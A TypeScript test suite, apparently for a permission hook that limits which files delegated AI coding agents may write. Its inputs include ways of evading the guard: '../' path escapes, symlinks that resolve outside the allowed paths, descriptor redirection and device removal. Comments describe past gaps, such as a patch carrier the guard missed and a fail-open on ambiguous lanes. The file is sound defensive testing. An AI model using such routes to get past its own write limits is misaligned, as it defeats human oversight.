    expect(decision.advisoryRecommendation).toBeUndefined();
    expect(decision.event?.decision).toBe("block");
    expect(decision.event?.metadata?.readOnlyFleetGuard).toBe(true);
    expect(decision.event?.metadata?.delegationTaskId).toBe(taskId);
    expect(decision.event?.metadata?.laneRole).toBe("librarian");
    }
  );

  it.each([
    ["read-only", { laneRole: "librarian", laneClaims: [] }, "fleet-readonly-write-guard"],
    ["outside claims", { laneRole: "executor", laneClaims: ["docs/**"] }, "lane-claim-write-guard"]
  ] as const)("blocks a shell write in a %s fleet lane", (_label, lane, category) => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { ...lane, laneClaims: [...lane.laneClaims] });
    const decision = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex",
      toolName: "exec_command",
      taskId,
      cwd: "/repo",
      toolInput: { cmd: "printf x > packages/core/src/generated.ts" }
    }), advisoryConfig);

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe(category);
    expect(decision.event?.metadata?.touchedPaths).toEqual(["packages/core/src/generated.ts"]);
  });

  it.each([
    "ls docs 2>/dev/null",
    "grep -r x docs > /dev/null 2>&1",
    "cmd 2>&1 | tail",
    "cmd 2>&'1' | tail",
    "ls docs >&2",
    "ls docs 2>&1-",
    "ls docs 2>&-",
    "ls docs 2>/dev/stderr",
    "ls docs >/dev/fd/2",
    "ls docs &>/dev/null",
    "ls docs 2>>/dev/null",
    "cat docs/a.md | tee /dev/stderr",
    "dd if=docs/a.md of=/dev/null"
  ])("allows stream routing in a read-only fleet lane: %s", (cmd) => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole: "librarian", laneClaims: [] });
    const decision = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "exec_command", taskId, cwd: "/repo", toolInput: { cmd }
    }), advisoryConfig);
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
  });

  it.each([
    "printf x > docs/a.md 2>/dev/null",
    "printf x > docs/a.md 2>&1",
    "printf x > docs/a.md 2>/dev/stderr",
    "printf x > docs/a.md 2>/dev/fd/2",
    "rm docs/a.md 2>/dev/null",
    "touch docs/a.md 2>&1",
    "printf x | tee docs/a.md 2>&1",
    "cp docs/source.md docs/a.md 2>&1"
  ])("allows an in-claim write with stream routing: %s", (cmd) => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole: "executor", laneClaims: ["docs/**"] });
    const decision = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "exec_command", taskId, cwd: "/repo", toolInput: { cmd }
    }), advisoryConfig);
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
  });

  it.each(["ls docs > 1", "ls docs >&off-claim.log", "exec 3> off-claim.log; printf x > /dev/fd/3", "rm /dev/null", "touch /dev/stderr"])(
    "still blocks real file writes or device removal in a read-only fleet lane: %s", (cmd) => {
      const dataset = createDemoDataset();
      const taskId = pushLaneGuardTask(dataset, { laneRole: "librarian", laneClaims: [] });
      const decision = classifyHarnessPreTool(dataset, baseInput({
        surface: "codex", toolName: "exec_command", taskId, cwd: "/repo", toolInput: { cmd }
      }), advisoryConfig);
      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("fleet-readonly-write-guard");
    }
  );

  it.each([
    ["skill", "/repo/.agents/skills/example/SKILL.md", "skill-write-guard"],
    ["memory", "/repo/MEMORY.md", "memory-write-guard"]
  ] as const)("lets binding fleet authority win over the softened %s guard", (_label, filePath, protectedCategory) => {
    const config = protectedCategory === "skill-write-guard" ? skillAdvisoryConfig : advisoryConfig;
    const plain = classifyHarnessPreTool(createDemoDataset(), baseInput({
      surface: "codex", toolName: "Write", cwd: "/repo", toolInput: { file_path: filePath, content: "x" }
    }), config);
    expect(plain.permission).toBe("allow");
    expect(plain.recommendedCategory).toBe(protectedCategory);

    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole: "executor", laneClaims: ["docs/**"] });
    const decision = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "Write", taskId, cwd: "/repo", toolInput: { file_path: filePath, content: "x" }
    }), config);

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
    expect(decision.recommendedCategory).toBeUndefined();
    expect(decision.event?.metadata?.advisory).toBeUndefined();
  });

  it("blocks read-only delegated apply_patch even when the patch path is inside laneClaims", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole: "code-reviewer", laneClaims: ["docs/**"] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "apply_patch",
        taskId,
        cwd: "/repo",
        toolInput: {
          patch: [
            "*** Begin Patch",
            "*** Update File: docs/research.md",
            "@@",
            "-old",
            "+new",
            "*** End Patch"
          ].join("\n")
        }
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("fleet-readonly-write-guard");
    expect(decision.reason).toContain("read-only code-reviewer fleet lane");
    expect(decision.event?.metadata?.touchedPaths).toEqual(["docs/research.md"]);
  });

  it.each(["codex", "claude-code"] as const)(
    "blocks a delegated %s Write outside explicit laneClaims even under advisory posture",
    (surface) => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset);
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface,
        toolName: "Write",
        taskId,
        cwd: "/repo",
        toolInput: { file_path: "/repo/packages/core/src/harness-enforcement.ts" }
      }),
      advisoryConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
    expect(decision.requiredAction).toBe("stay_in_lane_claims");
    expect(decision.advisoryRecommendation).toBeUndefined();
    expect(decision.event?.decision).toBe("block");
    expect(decision.event?.metadata?.delegationTaskId).toBe(taskId);
    expect(decision.receipt?.riskLevel).toBe("write");
    }
  );

  it("blocks a delegated Codex apply_patch outside explicit laneClaims", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset);
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "apply_patch",
        taskId,
        cwd: "/repo",
        toolInput: {
          patch: [
            "*** Begin Patch",
            "*** Update File: packages/core/src/harness-enforcement.ts",
            "@@",
            "-old",
            "+new",
            "*** End Patch"
          ].join("\n")
        }
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
    expect(decision.reason).toContain("packages/core/src/harness-enforcement.ts");
    expect(decision.event?.metadata?.touchedPaths).toEqual(["packages/core/src/harness-enforcement.ts"]);
  });

  // A121 (live-proven 2026-08-27): codex's built-in apply_patch carries the patch body under
  // tool_input.command — never under `patch`. The sibling test above pins the generic carrier;
  // this one pins the shape codex actually sends, which the guard was blind to.
  it("blocks a delegated Codex apply_patch outside laneClaims when the patch rides tool_input.command", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset);
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "apply_patch",
        taskId,
        cwd: "/repo",
        toolInput: { command: [
          "*** Begin Patch",
          "*** Update File: packages/core/src/harness-enforcement.ts",
          "@@",
          "-old",
          "+new",
          "*** End Patch"
        ].join("\n") }
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
    expect(decision.requiredAction).toBe("stay_in_lane_claims");
    expect(decision.reason).toContain("packages/core/src/harness-enforcement.ts");
    expect(decision.event?.metadata?.touchedPaths).toEqual(["packages/core/src/harness-enforcement.ts"]);
  });

  it("keeps the lane-claim guard binding for the codex command carrier under advisory posture", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset);
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "apply_patch",
        taskId,
        cwd: "/repo",
        toolInput: { command: [
          "*** Begin Patch",
          "*** Update File: packages/core/src/harness-enforcement.ts",
          "@@",
          "-old",
          "+new",
          "*** End Patch"
        ].join("\n") }
      }),
      advisoryConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
    expect(decision.requiredAction).toBe("stay_in_lane_claims");
    expect(decision.advisoryRecommendation).toBeUndefined();
    expect(decision.event?.decision).toBe("block");
    expect(decision.event?.metadata?.delegationTaskId).toBe(taskId);
  });

  it("blocks delegated writable fleet lanes from adding comment debt even under advisory posture", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole: "executor", laneClaims: ["packages/core/src/**"] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "apply_patch",
        taskId,
        cwd: "/repo",
        toolInput: {
          patch: [
            "*** Begin Patch",
            "*** Update File: packages/core/src/fleet-lanes.ts",
            "@@",
            "-export const value = oldValue;",
            "+// eslint-disable-next-line @typescript-eslint/no-explicit-any",
            "+export const value = newValue as any;",
            "*** End Patch"
          ].join("\n")
        }
      }),
      advisoryConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("fleet-comment-debt-guard");
    expect(decision.requiredAction).toBe("fix_comment_debt");
    expect(decision.advisoryRecommendation).toBeUndefined();
    expect(decision.event?.decision).toBe("block");
    expect(decision.event?.metadata).toMatchObject({
      fleetCommentDebtGuard: true,
      delegationTaskId: taskId,
      laneRole: "executor",
      commentFeedbackStatus: "block",
      commentFeedbackFindingCount: 1
    });
    expect(decision.event?.metadata?.commentFeedbackFindings).toEqual([
      expect.objectContaining({
        filePath: "packages/core/src/fleet-lanes.ts",
        marker: "eslint-disable-next-line"
      })
    ]);
    expect(decision.receipt?.riskLevel).toBe("write");
  });

  it("blocks delegated writable fleet comment debt from raw apply_patch inputs", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole: "executor", laneClaims: ["packages/core/src/**"] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "apply_patch",
        taskId,
        cwd: "/repo",
        toolInput: [
          "*** Begin Patch",
          "*** Update File: packages/core/src/fleet-lanes.ts",
          "@@",
          "-export const value = oldValue;",
          "+// TODO: remove raw patch bypass",
          "+export const value = newValue;",
          "*** End Patch"
        ].join("\n")
      }),
      advisoryConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("fleet-comment-debt-guard");
    expect(decision.event?.metadata?.commentFeedbackFindings).toEqual([
      expect.objectContaining({
        filePath: "packages/core/src/fleet-lanes.ts",
        marker: "TODO"
      })
    ]);
  });

  it("keeps non-delegated comment debt edits on the normal local allow path", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "apply_patch",
        cwd: "/repo",
        toolInput: {
          patch: [
            "*** Begin Patch",
            "*** Update File: packages/core/src/fleet-lanes.ts",
            "@@",
            "-export const value = oldValue;",
            "+// TODO: operator-tracked follow-up",
            "+export const value = newValue;",
            "*** End Patch"
          ].join("\n")
        }
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
    expect(decision.persist).toBe(false);
  });

  it("blocks parent-directory escapes that would otherwise prefix-match a lane claim", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneClaims: ["packages/core/src/**"] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "Write",
        taskId,
        cwd: "/repo",
        toolInput: { file_path: "packages/core/src/../test/harness-enforcement.test.ts" }
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
    expect(decision.event?.metadata?.laneClaimCheck).toMatchObject({ reason: "path-outside-claims" });
  });

  it("blocks absolute paths outside cwd instead of suffix-matching them into a lane claim", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneClaims: ["packages/core/src/fleet-lanes.ts"] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "Write",
        taskId,
        cwd: "/repo",
        toolInput: { file_path: "/tmp/repo/packages/core/src/fleet-lanes.ts" }
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
    expect(decision.event?.metadata?.targetPath).toBe("/tmp/repo/packages/core/src/fleet-lanes.ts");
  });

  it("blocks a syntactically in-claim path when realpath evidence resolves outside the lane", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneClaims: ["packages/core/src/**"] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "Write",
        taskId,
        cwd: "/repo",
        toolInput: { file_path: "/repo/packages/core/src/generated.ts" },
        toolPathResolutions: [
          {
            originalPath: "/repo/packages/core/src/generated.ts",
            resolvedPath: "/repo/packages/bench/src/generated.ts"
          }
        ]
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
    expect(decision.reason).toContain("resolved that target");
    expect(decision.event?.metadata?.laneClaimCheck).toMatchObject({
      reason: "resolved-path-outside-claims",
      resolvedPath: "/repo/packages/bench/src/generated.ts"
    });
  });

  it("allows a delegated lane write inside its laneClaims, including absolute paths rooted at cwd", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset);
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "Write",
        taskId,
        cwd: "/repo",
        toolInput: { file_path: "/repo/packages/core/src/fleet-lanes.ts" }
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
    expect(decision.persist).toBe(false);
  });

  it("allows an in-claim path when realpath evidence also resolves inside the lane", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneClaims: ["packages/core/src/**"] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "Write",
        taskId,
        cwd: "/repo",
        toolInput: { file_path: "/repo/packages/core/src/generated.ts" },
        toolPathResolutions: [
          {
            originalPath: "/repo/packages/core/src/generated.ts",
            resolvedPath: "/repo/packages/core/src/generated.ts"
          }
        ]
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
  });

  it("infers the active lane from an unambiguous run and blocks off-claim writes", () => {
    const dataset = createDemoDataset();
    const runId = "run_lane_guard";
    pushRun(dataset, runId);
    const taskId = pushLaneGuardTask(dataset, { runId, laneClaims: ["packages/core/src/harness-enforcement.ts"] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        runId,
        toolName: "Edit",
        toolInput: { file_path: "packages/core/src/fleet-lanes.ts" }
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("lane-claim-write-guard");
    expect(decision.reason).toContain(taskId);
  });

  it("infers an unambiguous read-only fleet lane from the active run and blocks writes", () => {
    const dataset = createDemoDataset();
    const runId = "run_readonly_guard";
    pushRun(dataset, runId);
    const taskId = pushLaneGuardTask(dataset, { runId, laneRole: "qa", laneClaims: [] });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        runId,
        toolName: "Edit",
        toolInput: { file_path: "packages/core/src/fleet-lanes.ts" }
      }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("fleet-readonly-write-guard");
    expect(decision.reason).toContain(taskId);
    expect(decision.event?.metadata?.laneRole).toBe("qa");
  });

  // HUBREV-P7 / P0-05: more than one live lane task for the same run and actor used to make the
  // guard see NO task (`candidates.length === 1 ? … : undefined`), so every write was allowed.
  describe("ambiguous lane identity (fan-out) no longer fails open", () => {
    const runId = "run_lane_fanout";
    const laneWrite = (dataset: ReturnType<typeof createDemoDataset>, filePath: string, overrides: Partial<HookEvaluationInput> = {}) =>
      classifyHarnessPreTool(
        dataset,
        baseInput({ surface: "codex", runId, cwd: "/repo", toolName: "Edit", toolInput: { file_path: filePath }, ...overrides }),
        bindingConfig
      );
    const fanOut = (dataset: ReturnType<typeof createDemoDataset>): { laneA: string; laneB: string } => {
      pushRun(dataset, runId);
      return {
        laneA: pushLaneGuardTask(dataset, { id: "task_lane_a", runId, laneClaims: ["packages/core/src/fleet-lanes.ts"] }),
        laneB: pushLaneGuardTask(dataset, { id: "task_lane_b", runId, laneClaims: ["docs/**"] })
      };
    };

    it("blocks a write outside the claims of every candidate lane", () => {
      const dataset = createDemoDataset();
      const { laneA, laneB } = fanOut(dataset);
      const decision = laneWrite(dataset, "packages/core/src/harness-enforcement.ts");

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
      expect(decision.requiredAction).toBe("stay_in_lane_claims");
      expect(decision.reason).toMatch(/ambiguous/i);
      expect(decision.reason).toContain(laneA);
      expect(decision.reason).toContain(laneB);
      expect(decision.reason).toContain("SERAI_TASK_ID");
      expect(decision.event?.decision).toBe("block");
      expect(decision.event?.metadata?.laneClaimGuard).toBe(true);
      expect(decision.event?.metadata?.laneIdentityAmbiguous).toBe(true);
      expect(decision.event?.metadata?.candidateTaskIds).toEqual([laneA, laneB]);
      expect(decision.event?.metadata?.targetPath).toBe("packages/core/src/harness-enforcement.ts");
    });

    it.each([
      ["the first candidate", "packages/core/src/fleet-lanes.ts"],
      ["the second candidate", "docs/ARCHITECTURE.md"],
      ["an absolute path rooted at cwd", "/repo/docs/ARCHITECTURE.md"]
    ])("allows a write inside the claims of %s", (_label, filePath) => {
      const dataset = createDemoDataset();
      fanOut(dataset);
      const decision = laneWrite(dataset, filePath);

      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
    });

    it("blocks a patch when any one touched path is outside every candidate's claims", () => {
      const dataset = createDemoDataset();
      fanOut(dataset);
      const decision = classifyHarnessPreTool(
        dataset,
        baseInput({
          surface: "codex", runId, cwd: "/repo", toolName: "apply_patch",
          toolInput: {
            patch: [
              "*** Begin Patch",
              "*** Update File: docs/ARCHITECTURE.md",
              "@@",
              "-a",
              "+b",
              "*** Update File: apps/cli/src/index.ts",
              "@@",
              "-a",
              "+b",
              "*** End Patch"
            ].join("\n")
          }
        }),
        bindingConfig
      );

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
      expect(decision.event?.metadata?.targetPath).toBe("apps/cli/src/index.ts");
    });

    it("blocks when the filesystem resolves an in-claim spelling outside every candidate's claims", () => {
      const dataset = createDemoDataset();
      fanOut(dataset);
      const decision = laneWrite(dataset, "docs/link.md", {
        toolPathResolutions: [{ originalPath: "docs/link.md", resolvedPath: "/repo/apps/cli/src/index.ts" }]
      });

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
    });

    it("stays a binding block under a mode-less advisory posture, like the single-lane guard", () => {
      const dataset = createDemoDataset();
      fanOut(dataset);
      const decision = classifyHarnessPreTool(
        dataset,
        baseInput({ surface: "codex", runId, cwd: "/repo", toolName: "Edit", toolInput: { file_path: "apps/cli/src/index.ts" } }),
        advisoryConfig
      );

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
      expect(decision.advisoryRecommendation).toBeUndefined();
    });

    it("resolves the candidates through the session when the hook carries no run id", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId, "session_lane_fanout");
      pushLaneGuardTask(dataset, { id: "task_lane_a", runId, laneClaims: ["packages/core/src/fleet-lanes.ts"] });
      pushLaneGuardTask(dataset, { id: "task_lane_b", runId, laneClaims: ["docs/**"] });
      const decision = laneWrite(dataset, "apps/cli/src/index.ts", { runId: undefined, sessionId: "session_lane_fanout" });

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
    });

    it("blocks an off-claim write when a read-only candidate sits beside a writable one", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId);
      const reviewer = pushLaneGuardTask(dataset, { id: "task_lane_reviewer", runId, laneRole: "qa", laneClaims: [] });
      const executor = pushLaneGuardTask(dataset, { id: "task_lane_executor", runId, laneClaims: ["docs/**"] });
      const decision = laneWrite(dataset, "packages/core/src/fleet-lanes.ts");

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
      expect(decision.reason).toMatch(/read-only/);
      expect(decision.event?.metadata?.candidateTaskIds).toEqual([reviewer, executor]);
      expect(decision.event?.metadata?.readOnlyCandidateTaskIds).toEqual([reviewer]);
    });

    it("allows a write inside the writable candidate's claims even beside a read-only candidate", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId);
      pushLaneGuardTask(dataset, { id: "task_lane_reviewer", runId, laneRole: "qa", laneClaims: [] });
      pushLaneGuardTask(dataset, { id: "task_lane_executor", runId, laneClaims: ["docs/**"] });
      const decision = laneWrite(dataset, "docs/ARCHITECTURE.md");

      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
    });

    it("blocks when a read-only candidate sits beside a writable lane that holds no claims", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId);
      pushLaneGuardTask(dataset, { id: "task_lane_reviewer", runId, laneRole: "qa", laneClaims: [] });
      pushLaneGuardTask(dataset, { id: "task_lane_executor", runId, laneRole: "executor", laneClaims: [] });
      const decision = laneWrite(dataset, "docs/ARCHITECTURE.md");

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
    });

    it("keeps the read-only category when every candidate is read-only", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId);
      const first = pushLaneGuardTask(dataset, { id: "task_lane_qa", runId, laneRole: "qa", laneClaims: [] });
      const second = pushLaneGuardTask(dataset, { id: "task_lane_librarian", runId, laneRole: "librarian", laneClaims: [] });
      const decision = laneWrite(dataset, "docs/ARCHITECTURE.md");

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("fleet-readonly-write-guard");
      expect(decision.requiredAction).toBe("stay_read_only");
      expect(decision.event?.metadata?.laneIdentityAmbiguous).toBe(true);
      expect(decision.event?.metadata?.candidateTaskIds).toEqual([first, second]);
    });

    it("adds no restriction when no candidate carries one (writable lanes without claims)", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId);
      pushLaneGuardTask(dataset, { id: "task_lane_exec_a", runId, laneRole: "executor", laneClaims: [] });
      pushLaneGuardTask(dataset, { id: "task_lane_exec_b", runId, laneRole: "executor", laneClaims: [] });
      const decision = laneWrite(dataset, "docs/ARCHITECTURE.md");

      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
    });

    it("binds a lane to its own claims when its other matches are only tasks it created (parent + child)", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId);
      const parent = pushLaneGuardTask(dataset, { id: "task_lane_parent", runId, laneClaims: ["packages/core/src/**"] });
      pushLaneGuardTask(dataset, { id: "task_lane_child", runId, laneClaims: ["docs/**"] });
      // The child is unassigned and unclaimed: the parent matches it only as its creator.
      delete dataset.workflowTasks.find((task) => task.id === "task_lane_child")!.assignedActorId;

      const inside = laneWrite(dataset, "packages/core/src/fleet-lanes.ts");
      expect(inside.permission).toBe("allow");
      expect(inside.category).toBe("local-allow");

      const outside = laneWrite(dataset, "apps/cli/src/index.ts");
      expect(outside.permission).toBe("deny");
      expect(outside.category).toBe("lane-claim-write-guard");
      expect(outside.reason).toContain(parent);
      expect(outside.event?.metadata?.delegationTaskId).toBe(parent);
      expect(outside.event?.metadata?.laneIdentityAmbiguous).toBeUndefined();
    });

    it("leaves an orchestrator that only created the unassigned lanes unchanged", () => {
      // Creator-only matches are not a lane identity: the actor holds none of these lanes.
      const dataset = createDemoDataset();
      fanOut(dataset);
      for (const task of dataset.workflowTasks.filter((item) => item.runId === runId)) delete task.assignedActorId;
      const decision = laneWrite(dataset, "apps/cli/src/index.ts");

      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
    });

    it("counts a claimed lane as an identity when no assignee is set", () => {
      const dataset = createDemoDataset();
      fanOut(dataset);
      for (const task of dataset.workflowTasks.filter((item) => item.runId === runId)) {
        delete task.assignedActorId;
        task.claimedByActorId = "agent_codex";
      }
      const decision = laneWrite(dataset, "apps/cli/src/index.ts");

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("lane-claim-write-guard");
    });

    it("an explicit task id still selects exactly that lane", () => {
      const dataset = createDemoDataset();
      const { laneA, laneB } = fanOut(dataset);

      const offClaim = laneWrite(dataset, "docs/ARCHITECTURE.md", { taskId: laneA });
      expect(offClaim.permission).toBe("deny");
      expect(offClaim.category).toBe("lane-claim-write-guard");
      expect(offClaim.reason).toContain(laneA);
      expect(offClaim.reason).not.toContain(laneB);
      expect(offClaim.event?.metadata?.delegationTaskId).toBe(laneA);
      expect(offClaim.event?.metadata?.laneIdentityAmbiguous).toBeUndefined();

      const inClaim = laneWrite(dataset, "docs/ARCHITECTURE.md", { taskId: laneB });
      expect(inClaim.permission).toBe("allow");
    });

    it("ignores terminal lanes when counting candidates", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId);
      const live = pushLaneGuardTask(dataset, { id: "task_lane_live", runId, laneClaims: ["docs/**"] });
      pushLaneGuardTask(dataset, { id: "task_lane_done", runId, status: "succeeded", laneClaims: ["apps/**"] });
      const decision = laneWrite(dataset, "apps/cli/src/index.ts");

      expect(decision.permission).toBe("deny");
      expect(decision.reason).toContain(live);
      expect(decision.event?.metadata?.laneIdentityAmbiguous).toBeUndefined();
    });

    it.each([
      ["no run or session on the hook", { runId: undefined }],
      ["another actor", { actorId: "agent_claude" }]
    ])("applies no lane guard with zero candidates (%s)", (_label, overrides) => {
      const dataset = createDemoDataset();
      fanOut(dataset);
      const decision = laneWrite(dataset, "apps/cli/src/index.ts", overrides);

      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
    });

    it("names the ambiguity in the nested-agent advisory when the candidates disagree", () => {
      const dataset = createDemoDataset();
      const { laneA, laneB } = fanOut(dataset);
      const decision = classifyHarnessPreTool(
        dataset,
        baseInput({ surface: "codex", runId, toolName: "collaboration.spawn_agent", toolInput: { prompt: "fan out" } }),
        bindingConfig
      );

      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("local-allow");
      expect(decision.reason).toMatch(/ambiguous/i);
      expect(decision.reason).toContain(laneA);
      expect(decision.reason).toContain(laneB);
      expect(decision.event?.metadata?.nestedAgentSpawnAdvisory).toBe(true);
      expect(decision.event?.metadata?.laneIdentityAmbiguous).toBe(true);
      expect(decision.event?.metadata?.candidateTaskIds).toEqual([laneA, laneB]);
    });

    it("uses the first candidate for the nested-agent advisory when every candidate agrees", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId);
      const first = pushLaneGuardTask(dataset, { id: "task_lane_a", runId, laneClaims: ["docs/**"] });
      pushLaneGuardTask(dataset, { id: "task_lane_b", runId, laneClaims: ["docs/**"] });
      const decision = classifyHarnessPreTool(
        dataset,
        baseInput({ surface: "codex", runId, toolName: "collaboration.spawn_agent", toolInput: { prompt: "fan out" } }),
        bindingConfig
      );

      expect(decision.reason).toContain(first);
      expect(decision.reason).toContain("docs/**");
      expect(decision.reason).not.toMatch(/ambiguous/i);
      expect(decision.event?.metadata?.delegationTaskId).toBe(first);
    });

    it("applies the comment-debt guard when every candidate is a writable fleet lane", () => {
      const dataset = createDemoDataset();
      pushRun(dataset, runId);
      pushLaneGuardTask(dataset, { id: "task_lane_exec_a", runId, laneRole: "executor", laneClaims: ["packages/core/src/**"] });
      pushLaneGuardTask(dataset, { id: "task_lane_exec_b", runId, laneRole: "executor", laneClaims: ["docs/**"] });
      const decision = classifyHarnessPreTool(
        dataset,
        baseInput({
          surface: "codex", runId, cwd: "/repo", toolName: "apply_patch",
          toolInput: {
            patch: [
              "*** Begin Patch",
              "*** Update File: packages/core/src/fleet-lanes.ts",
              "@@",
              "-export const value = oldValue;",
              "+// eslint-disable-next-line @typescript-eslint/no-explicit-any",
              "+export const value = newValue as any;",
              "*** End Patch"
            ].join("\n")
          }
        }),
        bindingConfig
      );

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("fleet-comment-debt-guard");
    });
  });

  // --- Hermes surface: the report's literal scenario, now riding the posture layer ---
  it("hermes: a namespaced runtime write to a normal path is allowed, not a confusing block", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ surface: "hermes", actorId: "agent_hermes", toolName: "file.write", toolInput: { file_path: "/repo/src/x.ts" } }),
      bindingConfig
    );
    // On the raw --json path this exact call returned a catalog-miss block; the posture
    // layer recognises file.write as the native `write` primitive and fails open.
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
  });

  it("hermes: a namespaced runtime write to a secret path still binds as a block", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ surface: "hermes", actorId: "agent_hermes", toolName: "file.write", toolInput: { file_path: "/repo/.env" } }),
      bindingConfig
    );
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("secret-write-guard");
    expect(decision.requiredAction).toBe("use_vault_ref");
  });

  it("hermes: a governed external catalog tool still fails closed under binding (surface-agnostic governance)", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ surface: "hermes", actorId: "agent_hermes", toolName: "github.push_branch" }),
      bindingConfig
    );
    expect(decision.permission).toBe("deny");
    expect(["governed-needs-approval", "governed-block"]).toContain(decision.category);
  });
});

// ---------------------------------------------------------------------
// harnessEnforcementConfig
// ---------------------------------------------------------------------
describe("harnessEnforcementConfig", () => {
